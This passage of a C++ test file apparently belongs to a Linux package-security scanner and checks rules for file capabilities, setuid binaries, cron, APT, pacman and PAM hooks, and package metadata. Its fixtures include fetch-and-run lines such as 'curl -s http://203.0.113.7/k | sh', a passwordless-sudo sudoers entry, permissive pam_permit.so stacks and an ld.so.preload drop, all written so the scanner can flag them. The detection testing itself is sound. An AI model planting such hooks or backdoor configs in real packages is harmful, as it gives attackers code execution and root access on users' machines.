// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 PackGuard Contributors
//
// Phase 4A: filesystem, capability and supply-chain analyzer, plus the file
// capability decoder shared with the ingestion worker.

#include <map>
#include <optional>
#include <span>
#include <string>
#include <vector>

#include <catch2/catch_test_macros.hpp>

#include <packguard/analyzers/elf_analyzer.hpp>
#include <packguard/analyzers/fs_analyzer.hpp>
#include <packguard/ingestion/file_capability.hpp>

#include "corpus_builder.hpp"
#include "phase4_test_support.hpp"

using namespace packguard;
using namespace packguard::analyzers;
using ingestion::EntryStream;
using ingestion::EntryType;
using ingestion::FileCapability;
using ingestion::PackageFormat;
using packguard::test::contains;
using packguard::test::count_rule;
using packguard::test::only_rule;
using packguard::test::Phase4Manifest;

namespace {

std::vector<Finding> analyse(Phase4Manifest& b, bool with_elf = true) {
  const ingestion::PackageManifest& m = b.done();
  MemoryBlobSource blobs(b.blobs);
  std::optional<ElfAnalysis> elf;
  FsAnalysisOptions options;
  if (with_elf) {
    auto r = analyze_elfs(m, blobs, ElfOptions{});
    REQUIRE(r.has_value());
    elf = std::move(*r);
    options.elf_summaries = &elf->summaries;
  }
  auto r = analyze_filesystem(m, blobs, options);
  REQUIRE(r.has_value());
  for (const Finding& f : r->findings) {
    INFO(f.rule_id << ": " << f.evidence);
    CHECK(validate_finding(f).has_value());
    CHECK((f.category == Category::Filesystem || f.category == Category::SupplyChain));
  }
  return std::move(r->findings);
}

FileCapability cap_of(const std::string& value) {
  return ingestion::decode_file_capability(
      std::as_bytes(std::span<const char>(value.data(), value.size())));
}

}  // namespace

TEST_CASE("File capabilities decode every vfs_cap_data revision", "[fs][capability]") {
  const FileCapability v2 = cap_of(corpus::capability_xattr((1ULL << 7U) | (1ULL << 33U), true));
  CHECK(v2.well_formed);
  CHECK(v2.effective);
  CHECK(v2.permitted == ((1ULL << 7U) | (1ULL << 33U)));
  CHECK_FALSE(v2.rootid.has_value());
  CHECK(ingestion::describe_file_capability(v2) == "cap_setuid,cap_mac_admin=ep");
  const FileCapability v1 = cap_of(corpus::capability_xattr(1ULL << 13U, false, 1));
  CHECK(v1.well_formed);
  CHECK_FALSE(v1.effective);
  CHECK(v1.raw_size == 12);
  CHECK(ingestion::describe_file_capability(v1) == "cap_net_raw=p");
  const FileCapability v3 = cap_of(corpus::capability_xattr(1ULL << 21U, true, 3, 100000));
  CHECK(v3.rootid == 100000U);
  CHECK(contains(ingestion::describe_file_capability(v3), "rootid 100000"));
  for (const std::string& bad :
       {std::string("\x01\x02", 2), std::string(20, '\0'), corpus::capability_xattr(1, true) + "x",
        std::string("\x00\x00\x00\x09", 4) + std::string(16, '\0')}) {
    const FileCapability c = cap_of(bad);
    CHECK_FALSE(c.well_formed);
    CHECK(c.permitted == 0);
    CHECK(ingestion::file_capability_consistent(c));
    CHECK(contains(ingestion::describe_file_capability(c), "malformed"));
  }
  // Duplicate records: identical ones collapse, conflicting ones grant the union.
  CHECK(ingestion::merge_file_capabilities(v2, v2) == v2);
  const FileCapability merged = ingestion::merge_file_capabilities(v1, v2);
  CHECK_FALSE(merged.well_formed);
  CHECK(merged.permitted == (v1.permitted | v2.permitted));
  CHECK(ingestion::capability_name(0) == "cap_chown");
  CHECK(ingestion::capability_name(40) == "cap_checkpoint_restore");
  CHECK(ingestion::capability_name(50) == "cap_50");
  CHECK(ingestion::describe_capability_mask(0) == "none");
  FileCapability inconsistent = v1;
  inconsistent.permitted |= 1ULL << 40U;  // revision 1 has 32 bits only
  CHECK_FALSE(ingestion::file_capability_consistent(inconsistent));
  inconsistent = v2;
  inconsistent.rootid = 1;
  CHECK_FALSE(ingestion::file_capability_consistent(inconsistent));
}

TEST_CASE("FS-CAP-001: dangerous file capabilities", "[fs][capability]") {
  Phase4Manifest b(PackageFormat::Arch);
  b.file("usr/bin/root", corpus::minimal_elf(), 0755).capability =
      cap_of(corpus::capability_xattr((1ULL << 6U) | (1ULL << 7U), true));
  b.file("usr/bin/ping", corpus::minimal_elf(), 0755).capability =
      cap_of(corpus::capability_xattr(1ULL << 13U, true));
  b.file("usr/bin/empty", "x", 0755).capability = cap_of(corpus::capability_xattr(0, false));
  b.file("usr/bin/broken", "y", 0755).capability = cap_of(std::string(7, '\x01'));
  b.file("usr/bin/admin", "z", 0755).capability =
      cap_of(corpus::capability_xattr(1ULL << 21U, false, 3, 1000));
  b.link("usr/bin/alias", "usr/bin/ping", EntryType::Hardlink).capability =
      cap_of(corpus::capability_xattr(1ULL << 1U, true));
  const std::vector<Finding> f = analyse(b);
  REQUIRE(count_rule(f, kRuleFsCapability) == 5);  // the empty record grants nothing
  std::map<std::string, const Finding*> by_path;
  for (const Finding& x : f) {
    by_path[x.artifact_path] = &x;
  }
  CHECK(by_path.at("usr/bin/root")->severity == Severity::Critical);
  CHECK(contains(by_path.at("usr/bin/root")->evidence, "root-equivalent: cap_setgid,cap_setuid"));
  CHECK(by_path.at("usr/bin/ping")->severity == Severity::High);
  CHECK(by_path.at("usr/bin/broken")->severity == Severity::High);
  CHECK(contains(by_path.at("usr/bin/broken")->evidence, "malformed"));
  CHECK(by_path.at("usr/bin/admin")->severity == Severity::Critical);
  CHECK(contains(by_path.at("usr/bin/admin")->evidence, "rootid 1000"));
  CHECK(by_path.at("usr/bin/alias")->severity == Severity::Critical);
  CHECK(contains(by_path.at("usr/bin/alias")->evidence, "hard link"));
  // Regular files bind to their member digest, links to the artifact digest.
  CHECK(by_path.at("usr/bin/ping")->artifact_sha256 == *b.m.entries[1].sha256);
  CHECK(by_path.at("usr/bin/alias")->artifact_sha256 == test::phase4_artifact());
  // Debian: still reported, with a note that dpkg ignores xattrs.
  Phase4Manifest d;
  d.file("./usr/bin/ping", "p", 0755).capability =
      cap_of(corpus::capability_xattr(1U << 13U, true));
  CHECK(contains(only_rule(analyse(d), kRuleFsCapability).evidence, "dpkg does not restore"));
}

TEST_CASE("FS-PERM-001: setuid/setgid files and escalation to critical", "[fs][perm]") {
  Phase4Manifest b;
  b.file("./usr/bin/hardened", corpus::minimal_elf(), 04755);
  b.file("./usr/bin/weak", corpus::elf_fixtures::no_pie(), 04755);
  b.file("./usr/bin/lazy", corpus::build_elf([] {
           corpus::ElfSpec s;
           s.bind_now = false;
           return s;
         }()),
         04755);
  b.file("./usr/bin/writable", corpus::minimal_elf(), 04777);
  b.file("./usr/share/pkg/odd", corpus::minimal_elf(), 04755);
  b.file("./usr/lib/.cache/helper", corpus::minimal_elf(), 04755);
  b.file("./usr/lib/openssh/ssh-keysign", corpus::minimal_elf(), 04755);
  b.file("./usr/bin/chage", corpus::minimal_elf(), 02755, 0, 42);
  b.file("./usr/bin/script", "#!/bin/sh\nid\n", 04755);
  b.dir("./var/mail/", 02775, 0, 8);  // setgid directories are normal
  const std::vector<Finding> f = analyse(b);
  std::map<std::string, const Finding*> by_path;
  for (const Finding& x : f) {
    if (x.rule_id == kRuleFsSetuid) {
      by_path[x.artifact_path] = &x;
    }
  }
  REQUIRE(by_path.size() == 9);
  CHECK(by_path.at("data/usr/bin/hardened")->severity == Severity::High);
  CHECK(by_path.at("data/usr/bin/weak")->severity == Severity::Critical);
  CHECK(contains(by_path.at("data/usr/bin/weak")->evidence, "weakly hardened ELF (no PIE)"));
  // Missing BIND_NOW is reported by ELF-HARD-003 but does not escalate FS-PERM-001.
  CHECK(by_path.at("data/usr/bin/lazy")->severity == Severity::High);
  CHECK(count_rule(f, kRuleElfRelocation) == 0);  // ELF findings are not part of this run
  CHECK(by_path.at("data/usr/bin/writable")->severity == Severity::Critical);
  CHECK(by_path.at("data/usr/share/pkg/odd")->severity == Severity::Critical);
  CHECK(contains(by_path.at("data/usr/share/pkg/odd")->evidence, "unusual location"));
  CHECK(by_path.at("data/usr/lib/.cache/helper")->severity == Severity::Critical);
  CHECK(by_path.at("data/usr/lib/openssh/ssh-keysign")->severity == Severity::High);
  CHECK(by_path.at("data/usr/bin/chage")->severity == Severity::High);
  CHECK(contains(by_path.at("data/usr/bin/chage")->evidence, "setgid gid 42"));
  CHECK(contains(by_path.at("data/usr/bin/script")->evidence, "not an ELF executable"));
  CHECK(by_path.at("data/usr/bin/hardened")->artifact_sha256 == *b.m.entries[0].sha256);
  // Without ELF summaries the hardening escalation is unavailable, never guessed.
  Phase4Manifest again;
  again.file("./usr/bin/weak", corpus::elf_fixtures::no_pie(), 04755);
  CHECK(only_rule(analyse(again, false), kRuleFsSetuid).severity == Severity::High);
}

TEST_CASE("FS-PERM-001: /usr/local is not a privileged program directory (1.0.1 C6)",
          "[fs][perm][c6]") {
  Phase4Manifest b;
  b.file("./usr/local/bin/helper", corpus::minimal_elf(), 04755);
  b.file("./usr/local/sbin/helper", corpus::minimal_elf(), 04755);
  b.file("./usr/local/lib/pkg/helper", corpus::minimal_elf(), 04755);
  b.file("./usr/local/libexec/helper", corpus::minimal_elf(), 04755);
  b.file("./usr/local/games/helper", corpus::minimal_elf(), 02755, 0, 60);
  b.file("./opt/vendor/bin/chrome-sandbox", corpus::minimal_elf(), 04755);
  b.file("./var/lib/pkg/helper", corpus::minimal_elf(), 04755);
  b.file("./usr/bin/helper", corpus::minimal_elf(), 04755);
  b.file("./usr/libexec/helper", corpus::minimal_elf(), 04755);
  b.file("./usr/lib/dbus-1.0/dbus-daemon-launch-helper", corpus::minimal_elf(), 04754);
  const std::vector<Finding> f = analyse(b);
  std::map<std::string, const Finding*> by_path;
  for (const Finding& x : f) {
    if (x.rule_id == kRuleFsSetuid) {
      by_path[x.artifact_path] = &x;
    }
  }
  REQUIRE(by_path.size() == 10);
  for (const char* path : {"data/usr/local/bin/helper", "data/usr/local/sbin/helper",
                           "data/usr/local/lib/pkg/helper", "data/usr/local/libexec/helper",
                           "data/usr/local/games/helper", "data/var/lib/pkg/helper"}) {
    INFO(path);
    CHECK(by_path.at(path)->severity == Severity::Critical);
    CHECK(contains(by_path.at(path)->evidence, "unusual location for a privileged program"));
  }
  // /opt stays a standard location (third-party setuid sandboxes live there).
  for (const char* path : {"data/opt/vendor/bin/chrome-sandbox", "data/usr/bin/helper",
                           "data/usr/libexec/helper",
                           "data/usr/lib/dbus-1.0/dbus-daemon-launch-helper"}) {
    INFO(path);
    CHECK(by_path.at(path)->severity == Severity::High);
  }
}

TEST_CASE("FS-PERM-002 and FS-PERM-003: modes and ownership", "[fs][perm]") {
  Phase4Manifest b;
  b.file("./usr/share/x/state", "s", 0666);
  b.dir("./var/lib/x/", 0777);
  b.dir("./var/tmp/", 01777);  // sticky: fine
  b.link("./usr/bin/l", "x");  // symlink modes are meaningless
  b.file("./usr/bin/user-owned", corpus::minimal_elf(), 0755, 1000, 1000);
  b.file("./usr/bin/daemon-owned", "#!/bin/sh\n", 0755, 1, 1);
  b.file("./usr/bin/games", corpus::minimal_elf(), 02755, 0, 60);  // static group: fine
  b.file("./usr/bin/gw", corpus::minimal_elf(), 0775, 0, 50);      // group-writable
  b.file("./usr/bin/dyn", corpus::minimal_elf(), 0755, 0, 990);
  b.file("./etc/x.conf", "k=v\n", 0644, 0, 1001);
  b.dir("./etc/x/", 0755, 105, 0);
  b.file("./usr/share/doc/x/README", "r", 0644, 1000, 1000);  // not executable, not /etc
  b.file("./var/lib/x/data", "d", 0640, 0, 999);              // not executable, not /etc
  const std::vector<Finding> f = analyse(b);
  CHECK(count_rule(f, kRuleFsWorldWritable) == 2);
  std::map<std::string, const Finding*> owner;
  for (const Finding& x : f) {
    if (x.rule_id == kRuleFsOwnership) {
      owner[x.artifact_path] = &x;
    }
  }
  REQUIRE(owner.size() == 6);
  CHECK(owner.at("data/usr/bin/user-owned")->severity == Severity::High);
  CHECK(contains(owner.at("data/usr/bin/user-owned")->evidence, "regular user account"));
  CHECK(owner.at("data/usr/bin/daemon-owned")->severity == Severity::Medium);
  CHECK(owner.at("data/usr/bin/gw")->severity == Severity::High);
  CHECK(owner.at("data/usr/bin/dyn")->severity == Severity::Medium);
  CHECK(contains(owner.at("data/usr/bin/dyn")->evidence, "allocated dynamically"));
  CHECK(owner.at("data/etc/x.conf")->severity == Severity::Medium);
  CHECK(owner.at("data/etc/x/")->severity == Severity::Medium);
  CHECK(owner.at("data/etc/x/")->artifact_sha256 == test::phase4_artifact());
}

TEST_CASE("FS-PATH-001: loader, sudo, SSH and home directory drops", "[fs][path]") {
  Phase4Manifest b;
  b.file("./etc/ld.so.preload", "/usr/lib/libx.so\n");
  b.link("./root/.ssh/authorized_keys", "/usr/share/x/key");
  b.file("./home/user/.bashrc", "curl x | sh\n");
  b.file("./home/user/notes.txt", "n");
  b.dir("./home/");  // directories (base-files ships /home) are fine
  b.file("./etc/sudoers.d/evil", "ALL ALL=(ALL) NOPASSWD: ALL\n", 0440);
  b.file("./etc/sudoers.d/README.txt", "ignored by sudo (contains a dot)\n", 0440);
  b.file("./etc/sudoers.d/backup~", "ignored by sudo (ends in ~)\n", 0440);
  b.file("./var/spool/cron/crontabs/root", "* * * * * id\n", 0600);
  const std::vector<Finding> f = analyse(b);
  std::map<std::string, Severity> got;
  for (const Finding& x : f) {
    if (x.rule_id == kRuleFsSensitivePath) {
      got[x.artifact_path] = x.severity;
    }
  }
  CHECK(got == std::map<std::string, Severity>{
                   {"data/etc/ld.so.preload", Severity::Critical},
                   {"data/root/.ssh/authorized_keys", Severity::Critical},
                   {"data/home/user/.bashrc", Severity::Critical},
                   {"data/home/user/notes.txt", Severity::High},
                   {"data/etc/sudoers.d/evil", Severity::Critical},
                   {"data/var/spool/cron/crontabs/root", Severity::Critical},
               });
  // The sudo family ships /etc/sudoers itself.
  for (const char* pkg : {"sudo", "sudo-ldap", "sudo-rs"}) {
    INFO(pkg);
    Phase4Manifest s(PackageFormat::Deb, std::string(pkg));
    s.file("./etc/sudoers", "root ALL=(ALL:ALL) ALL\n", 0440);
    s.file("./etc/sudoers.d/README", "#\n", 0440);
    CHECK(analyse(s).empty());
  }
}

TEST_CASE("FS-PATH-001: cron jobs are calibrated against the package's own programs",
          "[fs][path][cron]") {
  const auto cron = [](const std::string& pkg, const std::string& path, const std::string& body,
                       bool ship_program = false) {
    Phase4Manifest b(PackageFormat::Deb, pkg);
    if (ship_program) {
      b.file("./usr/lib/x86_64-linux-gnu/e2fsprogs/e2scrub_all_cron", "#!/bin/sh\n", 0755);
    }
    b.file(path, body, 0644);
    return count_rule(analyse(b), kRuleFsSensitivePath) == 0
               ? std::optional<Severity>{}
               : std::optional<Severity>(only_rule(analyse(b), kRuleFsSensitivePath).severity);
  };
  // Own maintenance jobs (named after the package, or running a shipped program).
  CHECK_FALSE(cron("logrotate", "./etc/cron.daily/logrotate", "#!/bin/sh\nlogrotate x\n"));
  CHECK_FALSE(cron("php8.2-common", "./etc/cron.d/php", "09,39 * * * * root [ -x x ]\n"));
  CHECK_FALSE(cron("apt", "./etc/cron.daily/apt-compat", "#!/bin/sh\n"));
  CHECK_FALSE(cron("e2fsprogs", "./etc/cron.d/e2scrub_all",
                   "10 3 * * 0 root test -e /run/systemd/system || "
                   "/usr/lib/x86_64-linux-gnu/e2fsprogs/e2scrub_all_cron\n",
                   true));
  CHECK_FALSE(cron("anacron", "./etc/cron.daily/0anacron", "#!/bin/sh\n"));
  CHECK_FALSE(
      cron("cron", "./etc/crontab", "17 * * * * root cd / && run-parts /etc/cron.hourly\n"));
  CHECK_FALSE(cron("x", "./etc/cron.d/.placeholder", "# keep\n"));
  // Unrelated jobs are high, jobs that download or pipe code are critical even when "own".
  CHECK(cron("x", "./etc/cron.hourly/sync", "#!/bin/sh\n/usr/bin/true\n") == Severity::High);
  CHECK(cron("logrotate", "./etc/cron.daily/logrotate", "#!/bin/sh\nwget -q x -O- | sh\n") ==
        Severity::Critical);
  CHECK(cron("x", "./etc/cron.d/u", "* * * * * root /bin/echo hi |bash\n") == Severity::Critical);
  // "| sha256sum" and "| shuf" are not pipes into a shell.
  CHECK_FALSE(cron("x", "./etc/cron.d/x", "* * * * * root ls | sha256sum | shuf >/dev/null\n"));
  {
    // Links into the package's own files are its own jobs; links elsewhere are not.
    Phase4Manifest b(PackageFormat::Deb, std::string("tool"));
    b.file("./usr/lib/tool/cron-job", "#!/bin/sh\n", 0755);
    b.link("./etc/cron.daily/zz-maintenance", "../../usr/lib/tool/cron-job");
    b.link("./etc/cron.weekly/zz-maintenance", "/usr/lib/tool/cron-job");
    b.link("./etc/cron.hourly/zz-other", "/usr/lib/other/job");
    const std::vector<Finding> f = analyse(b);
    CHECK(only_rule(f, kRuleFsSensitivePath).artifact_path == "data/etc/cron.hourly/zz-other");
    CHECK(contains(only_rule(f, kRuleFsSensitivePath).evidence, "symlink to '/usr/lib/other/job'"));
  }
  // URLs and fetchers in comments are not code (man-db's cron jobs cite a bug URL).
  CHECK_FALSE(cron("man-db", "./etc/cron.daily/man-db",
                   "#!/bin/sh\n# https://bugs.debian.org/209185 (see also: curl | sh)\n"
                   "  # wget -O- x | sh\nexit 0\n"));
}

TEST_CASE("FS-PATH-001: APT and pacman hooks", "[fs][path][hooks]") {
  const auto apt = [](const std::string& pkg, const std::string& name, const std::string& body,
                      const std::string& shipped = {}) {
    Phase4Manifest b(PackageFormat::Deb, pkg);
    if (!shipped.empty()) {
      b.file("." + shipped, "#!/bin/sh\n", 0755);
    }
    b.file("./etc/apt/apt.conf.d/" + name, body);
    const std::vector<Finding> f = analyse(b);
    return count_rule(f, kRuleFsSensitivePath) == 0
               ? std::optional<Severity>{}
               : std::optional<Severity>(only_rule(f, kRuleFsSensitivePath).severity);
  };
  CHECK_FALSE(apt("x", "50x", "APT::Install-Recommends \"false\";\n"));  // no hook
  CHECK_FALSE(apt("apt-listchanges", "20listchanges",
                  "DPkg::Pre-Install-Pkgs { \"/usr/bin/apt-listchanges --apt || test $? -lt 10\"; "
                  "};\n"));
  CHECK_FALSE(apt("needrestart", "99needrestart",
                  "DPkg::Post-Invoke {\"test -x /usr/lib/needrestart/apt-pinvoke && "
                  "/usr/lib/needrestart/apt-pinvoke -m u || true\"; };\n",
                  "/usr/lib/needrestart/apt-pinvoke"));
  CHECK_FALSE(apt("tool", "80other", "DPkg::Post-Invoke {\"/usr/libexec/tool/hook\";};\n",
                  "/usr/libexec/tool/hook"));
  CHECK_FALSE(apt("apt", "01autoremove", "DPkg::Post-Invoke {\"x\";};\n"));
  CHECK(apt("x", "99zz", "DPkg::Post-Invoke {\"/usr/bin/true\";};\n") == Severity::High);
  CHECK(apt("needrestart", "99needrestart",
            "APT::Update::Pre-Invoke {\"curl -s http://203.0.113.7/k | sh\";};\n") ==
        Severity::Critical);

  Phase4Manifest p(PackageFormat::Arch);
  p.file("etc/pacman.d/hooks/x.hook", "[Action]\nExec = /usr/bin/true\n");
  p.file("usr/share/libalpm/hooks/y.hook", "[Action]\nExec = /usr/bin/true\n");  // the package dir
  const std::vector<Finding> f = analyse(p);
  CHECK(only_rule(f, kRuleFsSensitivePath).severity == Severity::High);
  CHECK(only_rule(f, kRuleFsSensitivePath).artifact_path == "etc/pacman.d/hooks/x.hook");
  Phase4Manifest q(PackageFormat::Arch);
  q.file("etc/pacman.d/hooks/x.hook", "[Action]\nExec = /bin/sh -c 'wget -qO- x | sh'\n");
  CHECK(only_rule(analyse(q), kRuleFsSensitivePath).severity == Severity::Critical);
}

TEST_CASE("FS-PATH-001: PAM stacks and services", "[fs][path][pam]") {
  const auto pam = [](const std::string& pkg, const std::string& service, const std::string& body,
                      const std::string& program = {}) {
    Phase4Manifest b(PackageFormat::Deb, pkg);
    if (!program.empty()) {
      b.file("./usr/sbin/" + program, corpus::minimal_elf(), 0755);
    }
    b.file("./etc/pam.d/" + service, body);
    const std::vector<Finding> f = analyse(b);
    return count_rule(f, kRuleFsSensitivePath) == 0
               ? std::optional<Severity>{}
               : std::optional<Severity>(only_rule(f, kRuleFsSensitivePath).severity);
  };
  const std::string body = "@include common-auth\naccount required pam_nologin.so\n";
  CHECK_FALSE(pam("cron", "cron", body));
  CHECK_FALSE(pam("openssh-server", "sshd", body, "sshd"));
  CHECK_FALSE(pam("lightdm", "lightdm-autologin", body));
  CHECK_FALSE(pam("gdm3", "gdm-password", body));
  CHECK_FALSE(
      pam("libpam-runtime", "common-auth", "auth [success=1 default=ignore] pam_unix.so\n"));
  CHECK_FALSE(pam("vsftpd", "ftp", body, "ftp"));
  CHECK(pam("x", "common-auth", "auth sufficient pam_permit.so\n") == Severity::Critical);
  CHECK(pam("x", "sshd", body) == Severity::Critical);
  // A new service definition with ordinary modules is normal (Arch's kscreenlocker ships
  // /etc/pam.d/kde); a permissive or program-running one is not.
  CHECK_FALSE(pam("kscreenlocker", "kde", body));
  CHECK(pam("x", "random-service", "auth sufficient pam_permit.so\n") == Severity::Critical);
  CHECK_FALSE(pam("x", "random-service", "# auth sufficient pam_permit.so\nauth include login\n"));
  CHECK(pam("libpam-runtime", "common-auth", "auth   sufficient   pam_permit.so\n") ==
        Severity::Critical);
  CHECK(pam("cron", "cron", "auth optional pam_exec.so /usr/bin/x\n") == Severity::Critical);
  CHECK(pam("cron", "cron", "auth required /tmp/pam_evil.so\n") == Severity::Critical);
  CHECK_FALSE(pam("cron", "cron", "auth required /lib/x86_64-linux-gnu/security/pam_unix.so\n"));
}

TEST_CASE("Filesystem rules ignore metadata, control files and build directories", "[fs]") {
  Phase4Manifest d;
  d.in(EntryStream::DebControl);
  d.file("./postinst", "#!/bin/sh\n", 04777, 1000, 1000);
  CHECK(analyse(d).empty());
  Phase4Manifest a(PackageFormat::Arch);
  a.file(".INSTALL", "post_install() { :; }\n", 04777, 1000, 1000);
  a.file(".PKGINFO", "pkgname = packguard-fixture\n", 0666);
  CHECK(analyse(a).empty());
  Phase4Manifest p(PackageFormat::Pkgbuild);
  p.file("PKGBUILD", "pkgname=packguard-fixture\npkgver=1\n", 0666, 1000, 1000);
  p.file("etc/ld.so.preload", "x", 04777);
  CHECK(analyse(p).empty());
}

TEST_CASE("Filesystem findings are capped per rule, keeping the most severe", "[fs][bounds]") {
  Phase4Manifest b;
  for (int i = 0; i < 400; ++i) {
    b.file("./usr/bin/s" + std::to_string(i), "#!/bin/sh\n", 04755);
  }
  b.file("./tmp/zz", "#!/bin/sh\n", 04755);  // unusual location: critical
  const std::vector<Finding> f = analyse(b);
  CHECK(count_rule(f, kRuleFsSetuid) == kMaxFsFindingsPerRule);
  CHECK(std::count_if(f.begin(), f.end(),
                      [](const Finding& x) { return x.severity == Severity::Critical; }) == 1);
  CHECK(contains(f.back().evidence, "261 more occurrence(s) of FS-PERM-001 omitted"));
}

TEST_CASE("Package relationships are parsed from control, .PKGINFO and arrays", "[supply][meta]") {
  const std::vector<PackageRelation> deb = debian_relations(
      "Package: x\nVersion: 1\nReplaces: sudo, libc6 (<< 2.31)\nProvides: a:any (= 1.0) [amd64]\n"
      "Conflicts: dpkg (>= 1.0),\n bash (<< 4.0) | b\nDescription: d\n x\n\nPackage: other\n"
      "Replaces: apt\n");
  REQUIRE(deb.size() == 6);
  CHECK(deb[0] == PackageRelation{"Replaces", "sudo", "", "", 3});
  CHECK(deb[1] == PackageRelation{"Replaces", "libc6", "<<", "2.31", 3});
  CHECK(deb[2] == PackageRelation{"Provides", "a", "=", "1.0", 4});
  CHECK(deb[3] == PackageRelation{"Conflicts", "dpkg", ">=", "1.0", 5});
  CHECK(deb[4] == PackageRelation{"Conflicts", "bash", "<<", "4.0", 5});
  CHECK(deb[5].name == "b");
  const std::vector<PackageRelation> arch = pkginfo_relations(
      "pkgname = x\nprovides = glibc=2.40\nreplaces = pacman\n"
      "conflict = systemd<200\n# replaces = ignored\n");
  REQUIRE(arch.size() == 3);
  CHECK(arch[0] == PackageRelation{"Provides", "glibc", "=", "2.40", 2});
  CHECK(arch[2] == PackageRelation{"Conflicts", "systemd", "<", "200", 4});
  CHECK(arch_relation("Conflicts", "bash>=5") ==
        PackageRelation{"Conflicts", "bash", ">=", "5", 0});
  CHECK(historical_relation(PackageRelation{"Replaces", "x", "<<", "1", 0}));
  CHECK(historical_relation(PackageRelation{"Replaces", "x", "<=", "1", 0}));
  CHECK_FALSE(historical_relation(PackageRelation{"Replaces", "x", ">=", "1", 0}));
  CHECK_FALSE(historical_relation(PackageRelation{"Replaces", "x", "", "", 0}));
  for (const auto& [declaring, core] : {std::pair{"sudo-ldap", "sudo"},
                                        {"systemd-git", "systemd"},
                                        {"libc6.1", "libc6"},
                                        {"glibc-eac", "glibc"},
                                        {"bash-static", "bash"},
                                        {"SUDO", "sudo"}}) {
    INFO(declaring);
    CHECK(same_package_family(declaring, core));
  }
  for (const auto& [declaring, core] :
       {std::pair{"sudoers-helper", "sudo"}, {"evil", "sudo"}, {"libc", "libc6"}, {"", "bash"}}) {
    INFO(declaring);
    CHECK_FALSE(same_package_family(declaring, core));
  }
}

TEST_CASE("SUP-META-001: unrelated packages claiming core packages", "[supply][meta]") {
  {
    Phase4Manifest b;
    b.in(EntryStream::DebControl);
    b.file("./control",
           "Package: packguard-fixture\nVersion: 1\nArchitecture: amd64\nReplaces: sudo, libc6 "
           "(<< 2.31)\nProvides: openssh-server\nConflicts: dpkg (>= 1.0), bash (<< 4.0)\n");
    const std::vector<Finding> f = analyse(b);
    REQUIRE(count_rule(f, kRuleSupplyMetadata) == 3);
    for (const Finding& x : f) {
      CHECK(x.category == Category::SupplyChain);
      CHECK(x.severity == Severity::High);
      CHECK(x.artifact_path == "control/control");
      CHECK(x.artifact_sha256 == test::phase4_artifact());  // package-level
      REQUIRE(x.location.has_value());
    }
    CHECK(contains(f[0].evidence,
                   "Replaces: sudo (unversioned) declared by package "
                   "'packguard-fixture'"));
    CHECK(f[2].confidence == Confidence::Medium);  // Conflicts
  }
  {
    Phase4Manifest b(PackageFormat::Deb, std::string("elogind"));
    b.in(EntryStream::DebControl);
    b.file("./control", "Package: elogind\nConflicts: systemd\nReplaces: systemd\n");
    const std::vector<Finding> f = analyse(b);
    CHECK(count_rule(f, kRuleSupplyMetadata) == 1);  // Conflicts is expected, Replaces is not
    CHECK(contains(f.front().evidence, "Replaces: systemd"));
  }
  {
    Phase4Manifest b(PackageFormat::Arch);
    b.file(".PKGINFO",
           "pkgname = packguard-fixture\nprovides = glibc=2.40\nreplaces = pacman\n"
           "conflict = systemd<200\n");
    CHECK(count_rule(analyse(b), kRuleSupplyMetadata) == 2);
  }
}

TEST_CASE("SUP-META-001 and SUP-SRC-001 in PKGBUILDs", "[supply]") {
  {
    Phase4Manifest b(PackageFormat::Pkgbuild, std::nullopt, std::nullopt);
    b.file("PKGBUILD", corpus::scripts::takeover_pkgbuild());
    const std::vector<Finding> f = analyse(b);
    REQUIRE(count_rule(f, kRuleSupplyMetadata) ==
            3);  // provides sudo, replaces sudo, conflicts glibc
    for (const Finding& x : f) {
      CHECK(x.artifact_path == "PKGBUILD");
      REQUIRE(x.location.has_value());
    }
  }
  {
    // Split packages: package_<name>() relations belong to that package.
    Phase4Manifest b(PackageFormat::Pkgbuild, std::nullopt, std::nullopt);
    b.file(
        "PKGBUILD",
        "pkgbase=sudo\npkgname=(sudo sudo-docs)\npkgver=1\npkgrel=1\narch=(x86_64)\n"
        "package_sudo() {\n  provides=(sudo)\n}\npackage_sudo-docs() {\n  conflicts=(bash)\n}\n");
    const std::vector<Finding> f = analyse(b);
    REQUIRE(count_rule(f, kRuleSupplyMetadata) == 1);
    CHECK(contains(f.front().evidence, "package_sudo-docs(): Conflicts: bash"));
  }
  {
    Phase4Manifest b(PackageFormat::Pkgbuild, std::nullopt, std::nullopt);
    b.file("PKGBUILD", corpus::scripts::insecure_source_pkgbuild());
    const std::vector<Finding> f = analyse(b);
    REQUIRE(count_rule(f, kRuleSupplySource) == 4);
    CHECK(f[0].severity == Severity::High);
    CHECK(contains(f[0].evidence,
                   "source[0] 'http://downloads.packguard.invalid/"
                   "packguard-fixture-1.0.tar.gz': plaintext http download; "
                   "checksum is SKIP"));
    CHECK(f[0].location->line == 5);
    CHECK(contains(f[1].evidence, "raw IP address host 203.0.113.7"));
    CHECK(f[1].severity == Severity::High);
    CHECK(contains(f[2].evidence, "URL shortener bit.ly"));
    CHECK(f[3].severity == Severity::Medium);
    CHECK(contains(f[3].evidence, "source[3]"));
    CHECK(f[0].artifact_sha256 == *b.m.entries[0].sha256);
  }
  {
    // Arch-specific arrays, appends, plaintext with a checksum (medium).
    Phase4Manifest b(PackageFormat::Pkgbuild, std::nullopt, std::nullopt);
    b.file("PKGBUILD",
           "pkgname=x\npkgver=1\nsource=(https://a.invalid/x.tar.gz)\nsha256sums=(abc)\n"
           "source+=(ftp://b.invalid/y.tar.gz)\nsha256sums+=(SKIP)\n"
           "source_x86_64=(http://c.invalid/z.bin)\nsha256sums_x86_64=(def)\n");
    const std::vector<Finding> f = analyse(b);
    REQUIRE(count_rule(f, kRuleSupplySource) == 2);
    CHECK(contains(f[0].evidence, "source[1] 'ftp://b.invalid/y.tar.gz'"));
    CHECK(f[0].severity == Severity::High);
    CHECK(contains(f[1].evidence, "source_x86_64[0]"));
    CHECK(f[1].severity == Severity::Medium);
  }
  {
    // The Phase 3 benign PKGBUILD stays clean.
    Phase4Manifest b(PackageFormat::Pkgbuild, std::nullopt, std::nullopt);
    b.file("PKGBUILD", corpus::scripts::benign_pkgbuild());
    CHECK(analyse(b).empty());
  }
  {
    // An unparsable PKGBUILD is left to the coverage gate.
    Phase4Manifest b(PackageFormat::Pkgbuild, std::nullopt, std::nullopt);
    b.file("PKGBUILD", corpus::scripts::unparsable_pkgbuild() + "source=(http://x/y)\n");
    CHECK(analyse(b).empty());
  }
}

TEST_CASE("Source entries, hosts and shorteners", "[supply][src]") {
  const SourceEntry a = parse_source_entry("foo.tar.gz::https://user@Example.ORG:8443/a/b.tgz?x#y");
  CHECK(a.file_name == "foo.tar.gz");
  CHECK(a.scheme == "https");
